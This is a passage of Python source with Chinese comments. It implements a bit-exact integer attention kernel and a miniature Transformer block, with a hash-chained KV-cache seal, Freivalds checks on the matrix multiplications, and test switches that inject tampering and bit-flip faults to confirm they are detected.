    kv_v = TensorBank("kv_v_t1", domain_id=1, rows=seq_len, cols=d_head, perms="RW", data=v_mat)

    # 1) 构造只增 KV-Cache 逐令牌哈希链（每新增 1 个 token，链头锁定历史全部 K/V）
    def _kv_chain_head(km: list[list[int]], vm: list[list[int]]) -> str:
        head = "0" * 64
        for t in range(seq_len):
            row_bytes = bytearray()
            for val in km[t] + vm[t]:
                row_bytes.extend(int(val).to_bytes(8, "little", signed=True))
            head = _sha256_hex(head.encode("ascii") + bytes(row_bytes))
        return head

    sealed_kv_head = _kv_chain_head(k_mat, v_mat)

    try:
        if fault_inject == "kv_cross_tenant":
            kv_k.read_matrix(caller_domain=2)
        if fault_inject == "kv_history_tamper":
            kv_k.data[0][0] ^= 1
        k_live = kv_k.read_matrix(caller_domain=1)
        v_live = kv_v.read_matrix(caller_domain=1)
    except AIFault as flt:
        return {
            "ok": False, "fault": FAULT_LABELS[flt.kind], "reasons": [flt.detail],
            "squashed_effects": 1, "kv_chain_head": sealed_kv_head,
        }

    live_kv_head = _kv_chain_head(k_live, v_live)
    if live_kv_head != sealed_kv_head:
        return {
            "ok": False, "fault": "F04",
            "reasons": ["KV-Cache 历史令牌链头被篡改（违反只增单调密封）"],
            "squashed_effects": 1, "kv_chain_head": live_kv_head,
        }

    # 2) Plane A: 计算因果注意力分数 S = (Q * K^T) >> 16，再经整数 Softmax 得 P，再算 O = P * V
    kt_mat = [[k_live[j][d] for j in range(seq_len)] for d in range(d_head)]
    s_raw, s_q16, macs_qk = matmul_q16_exact(q_mat, kt_mat)
    p_mat = [_det_int_softmax_row(s_q16[i], i + 1) for i in range(seq_len)]
    o_raw, o_q16, macs_pv = matmul_q16_exact(p_mat, v_live)

    if fault_inject == "attn_sdc_bitflip":
        o_raw[seq_len - 1][0] ^= 1
        o_q16[seq_len - 1][0] = o_raw[seq_len - 1][0] >> Q_BITS

    # 3) Plane B: 对 Q*K^T 与 P*V 两段乘加分别执行正向量 Freivalds O(k·T·d) 核验
    seed_qk = _canon({"kv": sealed_kv_head, "stage": "qk"})
    chk_qk = verify_matmul_freivalds(q_mat, kt_mat, s_raw, s_q16, seed_bytes=seed_qk, rounds=rounds)
    seed_pv = _canon({"kv": sealed_kv_head, "stage": "pv"})
    chk_pv = verify_matmul_freivalds(p_mat, v_live, o_raw, o_q16, seed_bytes=seed_pv, rounds=rounds)

    if not chk_qk["ok"] or not chk_pv["ok"]:
        reason = chk_qk["reason"] or chk_pv["reason"]
        return {
            "ok": False, "fault": "F_SDC_MISMATCH", "reasons": [reason],
            "squashed_effects": 1, "kv_chain_head": sealed_kv_head,
            "freivalds_macs": chk_qk["verifier_macs"] + chk_pv["verifier_macs"],
        }

    out_sum = sum(sum(row) for row in o_q16)
    return {
        "ok": True,
        "seq_len": seq_len,
        "d_head": d_head,
        "fault": None,
        "reasons": [],
        "squashed_effects": 0,
        "prover_macs": macs_qk + macs_pv,
        "freivalds_macs": chk_qk["verifier_macs"] + chk_pv["verifier_macs"],
        "kv_chain_head": sealed_kv_head,
        "output_sum": out_sum,
    }


# ================================================================ A4. 确定性完整微型 Transformer 块（RMSNorm + 多头注意力 + FFN）

def _isqrt_u64(n: int) -> int:
    """位精确整数平方根（纯整数迭代，零 `math.sqrt` 浮点依赖，Python 与 Loment 逐位同答）。"""
    if n <= 0:
        return 0
    x = n
    y = (x + 1) >> 1
    while y < x:
        x = y
        y = (x + n // x) >> 1
    return x


def _sdiv_trunc(num: int, den: int) -> int:
    """向零截断有符号整数除法（与 LLVM `sdiv` / Loment `i64 /` 逐位一致）。"""
    if den == 0:
        return 0
    if num < 0:
        return -((-num) // den)
    return num // den


def rmsnorm_q16_exact(mat: list[list[int]]) -> list[list[int]]:
    """位精确纯整数 Q16.16 RMSNorm（零浮点、零 libm 依赖）。"""
    out: list[list[int]] = []
    for row in mat:
        d = len(row)
        ms = 0
        for v in row:
            sv = v >> 8
            ms += sv * sv
        rms = _isqrt_u64((ms // d) + 1)
        if rms < 1:
            rms = 1
        out.append([_sdiv_trunc(v * 256, rms) for v in row])
    return out


def run_transformer_block_dual_plane(
    seq_len: int = 4,
    d_model: int = 8,
    n_heads: int = 2,
    *,
    seed: int = 2026,
    rounds: int = 2,
    fault_inject: str | None = None,
) -> dict:
    """A4: 端到端确定性微型 Transformer 块（Pre-RMSNorm -> 多头因果注意力+分头 KV 链 -> 残差 -> Pre-RMSNorm -> FFN -> 残差）。

    支持 3 类先红层故障注入：
      * `"weight_tamper"`：篡改 FFN 只读密封权重分体 ⇒ `F04`
      * `"kv_history_tamper"`：篡改第 0 头 KV-Cache 历史令牌 ⇒ `F04`
      * `"layer_sdc_bitflip"`：在 FFN 输出原始累加矩阵注入单元素 1-LSB SDC ⇒ Freivalds 100% 捕获
    """
    if d_model <= 0 or n_heads <= 0 or (d_model % n_heads) != 0:
        raise ValueError("d_model 必须为 n_heads 的正整数倍")
    d_head = d_model // n_heads

    x_in = make_deterministic_matrix(seq_len, d_model, seed=seed)
    w_q = TensorBank("wq_bank", -1, d_model, d_model, "R", make_deterministic_matrix(d_model, d_model, seed=seed + 1))
    w_k = TensorBank("wk_bank", -1, d_model, d_model, "R", make_deterministic_matrix(d_model, d_model, seed=seed + 2))
    w_v = TensorBank("wv_bank", -1, d_model, d_model, "R", make_deterministic_matrix(d_model, d_model, seed=seed + 3))
    w_1 = TensorBank("w1_ffn", -1, d_model, d_model, "R", make_deterministic_matrix(d_model, d_model, seed=seed + 4))
    w_2 = TensorBank("w2_ffn", -1, d_model, d_model, "R", make_deterministic_matrix(d_model, d_model, seed=seed + 5))

    if fault_inject == "weight_tamper":
        w_2.data[0][0] ^= 1
    try:
        mq = w_q.read_matrix(1)
        mk = w_k.read_matrix(1)
        mv = w_v.read_matrix(1)
        m1 = w_1.read_matrix(1)
        m2 = w_2.read_matrix(1)
    except AIFault as flt:
        return {"ok": False, "fault": FAULT_LABELS[flt.kind], "reasons": [flt.detail], "squashed_effects": 1}

    # 1) Pre-RMSNorm 1 + Q/K/V 线性投影
    xn1 = rmsnorm_q16_exact(x_in)
    q_raw, q_all, mac_q = matmul_q16_exact(xn1, mq)
    k_raw, k_all, mac_k = matmul_q16_exact(xn1, mk)
    v_raw, v_all, mac_v = matmul_q16_exact(xn1, mv)

    # 2) 多头只增 KV-Cache 密封链（所有头按顺序写入同一租户链头）
    def _multihead_kv_head(km: list[list[int]], vm: list[list[int]]) -> str:
        head = "0" * 64
        for t in range(seq_len):
            buf = bytearray()
            for val in km[t] + vm[t]:
                buf.extend(int(val).to_bytes(8, "little", signed=True))
            head = _sha256_hex(head.encode("ascii") + bytes(buf))
        return head

    kv_seal = _multihead_kv_head(k_all, v_all)
    if fault_inject == "kv_history_tamper":
        k_all[0][0] ^= 1
    if _multihead_kv_head(k_all, v_all) != kv_seal:
        return {"ok": False, "fault": "F04", "reasons": ["多头 KV-Cache 链头遭历史篡改"], "squashed_effects": 1}

    # 3) 分头因果自注意力 + 拼接
    attn_concat = [[0] * d_model for _ in range(seq_len)]
    prover_macs = mac_q + mac_k + mac_v
    freiv_macs = 0
    for h in range(n_heads):
        lo, hi = h * d_head, (h + 1) * d_head
        qh = [row[lo:hi] for row in q_all]
        kh = [row[lo:hi] for row in k_all]
        vh = [row[lo:hi] for row in v_all]
        kht = [[kh[j][d] for j in range(seq_len)] for d in range(d_head)]
        sr, sq, m_s = matmul_q16_exact(qh, kht)
        ph = [_det_int_softmax_row(sq[i], i + 1) for i in range(seq_len)]
        orr, oq, m_o = matmul_q16_exact(ph, vh)
        prover_macs += m_s + m_o
        c1 = verify_matmul_freivalds(qh, kht, sr, sq, seed_bytes=kv_seal.encode("ascii"), rounds=rounds)
        c2 = verify_matmul_freivalds(ph, vh, orr, oq, seed_bytes=kv_seal.encode("ascii"), rounds=rounds)
        freiv_macs += c1["verifier_macs"] + c2["verifier_macs"]
        if not c1["ok"] or not c2["ok"]:
            return {"ok": False, "fault": "F_SDC_MISMATCH", "reasons": [c1["reason"] or c2["reason"]], "squashed_effects": 1}
        for i in range(seq_len):
            attn_concat[i][lo:hi] = oq[i]

    # 4) 残差 1 -> Pre-RMSNorm 2 -> FFN (ReLU) -> 残差 2
    h1 = [[x_in[i][j] + attn_concat[i][j] for j in range(d_model)] for i in range(seq_len)]
    h1n = rmsnorm_q16_exact(h1)
    f1_raw, f1_q, m_f1 = matmul_q16_exact(h1n, m1)
    f1_act = relu_q16(f1_q)
    f2_raw, f2_q, m_f2 = matmul_q16_exact(f1_act, m2)
    prover_macs += m_f1 + m_f2

    if fault_inject == "layer_sdc_bitflip":
        f2_raw[seq_len - 1][d_model - 1] ^= 1
        f2_q[seq_len - 1][d_model - 1] = f2_raw[seq_len - 1][d_model - 1] >> Q_BITS

    cf1 = verify_matmul_freivalds(h1n, m1, f1_raw, f1_q, seed_bytes=kv_seal.encode("ascii"), rounds=rounds)
    cf2 = verify_matmul_freivalds(f1_act, m2, f2_raw, f2_q, seed_bytes=kv_seal.encode("ascii"), rounds=rounds)
    freiv_macs += cf1["verifier_macs"] + cf2["verifier_macs"]
    if not cf1["ok"] or not cf2["ok"]:
        return {"ok": False, "fault": "F_SDC_MISMATCH", "reasons": [cf1["reason"] or cf2["reason"]], "squashed_effects": 1}

    y_out = [[h1[i][j] + f2_q[i][j] for j in range(d_model)] for i in range(seq_len)]
    out_sum = sum(sum(r) for r in y_out)
    return {
        "ok": True,
        "seq_len": seq_len,
        "d_model": d_model,
        "n_heads": n_heads,
        "fault": None,
        "reasons": [],
        "squashed_effects": 0,
        "prover_macs": prover_macs,
        "freivalds_macs": freiv_macs,
        "kv_chain_head": kv_seal,
        "output_sum": out_sum,
    }
